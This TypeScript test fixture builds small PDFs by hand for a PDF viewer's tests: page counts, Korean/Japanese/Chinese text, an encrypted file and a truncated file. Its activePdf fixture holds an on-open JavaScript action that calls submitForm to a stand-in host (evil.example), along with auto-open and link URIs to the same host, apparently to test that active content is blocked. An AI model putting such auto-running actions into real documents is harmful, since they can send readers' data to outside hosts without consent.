/**
 * Small PDF files written by hand for the tests of the PDF viewer, so that no
 * binary file is needed: every text in them is made up.
 */

type Obj = string | { dict: string; data: Buffer };

function build(objects: Obj[], trailer = ""): Buffer {
  const parts: Buffer[] = [Buffer.from("%PDF-1.7\n")];
  const offsets: number[] = [];
  let at = parts[0].length;
  const push = (part: Buffer) => {
    parts.push(part);
    at += part.length;
  };
  objects.forEach((object, i) => {
    offsets.push(at);
    push(Buffer.from(`${i + 1} 0 obj\n`));
    if (typeof object === "string") push(Buffer.from(object, "latin1"));
    else {
      push(Buffer.from(`<< ${object.dict} /Length ${object.data.length} >>\nstream\n`));
      push(object.data);
      push(Buffer.from("\nendstream"));
    }
    push(Buffer.from("\nendobj\n"));
  });
  const xref = at;
  const rows = offsets.map((offset) => `${String(offset).padStart(10, "0")} 00000 n \n`).join("");
  push(
    Buffer.from(
      `xref\n0 ${objects.length + 1}\n0000000000 65535 f \n${rows}trailer\n<< /Size ${objects.length + 1} /Root 1 0 R ${trailer} >>\nstartxref\n${xref}\n%%EOF\n`,
    ),
  );
  return Buffer.concat(parts);
}

const PAGE = "/Type /Page /Parent 2 0 R /MediaBox [0 0 595 842]";
const HELVETICA = "<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>";

/** `count` pages, each with its number, in a standard font that is not in the file. */
export function pagesPdf(count: number): Buffer {
  const kids = Array.from({ length: count }, (_, i) => `${4 + i * 2} 0 R`).join(" ");
  const pages = Array.from({ length: count }, (_, i): Obj[] => [
    `<< ${PAGE} /Resources << /Font << /F 3 0 R >> >> /Contents ${5 + i * 2} 0 R >>`,
    { dict: "", data: Buffer.from(`BT /F 28 Tf 60 740 Td (Made-up page ${i + 1}) Tj ET`) },
  ]);
  return build([
    "<< /Type /Catalog /Pages 2 0 R >>",
    `<< /Type /Pages /Count ${count} /Kids [${kids}] >>`,
    HELVETICA,
    ...pages.flat(),
  ]);
}

export const CJK_LINES = {
  ko: "계약서 수정본입니다",
  ja: "契約書の修正版です",
  zh: "这是修改后的合同",
};

/** Korean, Japanese and Chinese in fonts that are only named, not in the file. */
export function cjkPdf(): Buffer {
  const fonts = [
    { base: "HYSMyeongJo-Medium", map: "UniKS-UTF16-H", order: "Korea1", text: CJK_LINES.ko },
    { base: "HeiseiMin-W3", map: "UniJIS-UTF16-H", order: "Japan1", text: CJK_LINES.ja },
    { base: "STSong-Light", map: "UniGB-UTF16-H", order: "GB1", text: CJK_LINES.zh },
  ];
  const hex = (text: string) => Buffer.from(text, "utf16le").swap16().toString("hex");
  const lines = fonts.map((font, i) => `/F${i} 34 Tf 0 -80 Td <${hex(font.text)}> Tj`);
  return build([
    "<< /Type /Catalog /Pages 2 0 R >>",
    "<< /Type /Pages /Count 1 /Kids [3 0 R] >>",
    `<< ${PAGE} /Resources << /Font << /F0 5 0 R /F1 7 0 R /F2 9 0 R >> >> /Contents 4 0 R >>`,
    { dict: "", data: Buffer.from(`BT 60 800 Td ${lines.join(" ")} ET`) },
    ...fonts.flatMap((font, i): Obj[] => [
      `<< /Type /Font /Subtype /Type0 /BaseFont /${font.base} /Encoding /${font.map} /DescendantFonts [${6 + i * 2} 0 R] >>`,
      `<< /Type /Font /Subtype /CIDFontType0 /BaseFont /${font.base} /CIDSystemInfo << /Registry (Adobe) /Ordering (${font.order}) /Supplement 1 >> /DW 1000 /FontDescriptor << /Type /FontDescriptor /FontName /${font.base} /Flags 6 /FontBBox [0 -120 1000 880] /ItalicAngle 0 /Ascent 880 /Descent -120 /CapHeight 700 /StemV 80 >> >>`,
    ]),
  ]);
}

/** The size header of a 10 by 10 JPEG 2000 picture, and then nothing. */
const BROKEN_JPX = Buffer.from(
  "ff4fff51002f00000000000a0000000a00000000000000000000000a0000000a00000000000000000003070101070101070101ffd9",
  "hex",
);

/** Runs a script when opened, links to a site, carries a file and a broken JPEG 2000 picture. */
export function activePdf(): Buffer {
  return build([
    "<< /Type /Catalog /Pages 2 0 R /OpenAction << /S /JavaScript /JS (app.alert\\('RAN'\\); this.submitForm\\('https://evil.example/'\\);) >> /Names << /EmbeddedFiles << /Names [(a.html) 7 0 R] >> >> >>",
    "<< /Type /Pages /Count 1 /Kids [3 0 R] >>",
    `<< ${PAGE} /Resources << /Font << /F 5 0 R >> /XObject << /I 8 0 R >> >> /Contents 4 0 R /Annots [6 0 R] /AA << /O << /S /URI /URI (https://evil.example/open) >> >> >>`,
    {
      dict: "",
      data: Buffer.from(
        "q 200 0 0 200 60 400 cm /I Do Q BT /F 28 Tf 60 740 Td (A link is here) Tj ET",
      ),
    },
    HELVETICA,
    "<< /Type /Annot /Subtype /Link /Rect [50 720 400 780] /Border [0 0 2] /A << /S /URI /URI (https://evil.example/click) >> >>",
    "<< /Type /Filespec /F (a.html) >>",
    {
      dict: "/Type /XObject /Subtype /Image /Width 10 /Height 10 /ColorSpace /DeviceRGB /BitsPerComponent 8 /Filter /JPXDecode",
      data: BROKEN_JPX,
    },
  ]);
}

/** Asks for a password: the values fit no password at all. */
export function lockedPdf(): Buffer {
  const none = "00".repeat(32);
  return build(
    [
      "<< /Type /Catalog /Pages 2 0 R >>",
      "<< /Type /Pages /Count 0 /Kids [] >>",
      `<< /Filter /Standard /V 1 /R 2 /Length 40 /P -4 /O <${none}> /U <${"11".repeat(32)}> >>`,
    ],
    `/Encrypt 3 0 R /ID [<${none}> <${none}>]`,
  );
}

export const DAMAGED_PDF = Buffer.from("%PDF-1.7\nthis is where the file ends");
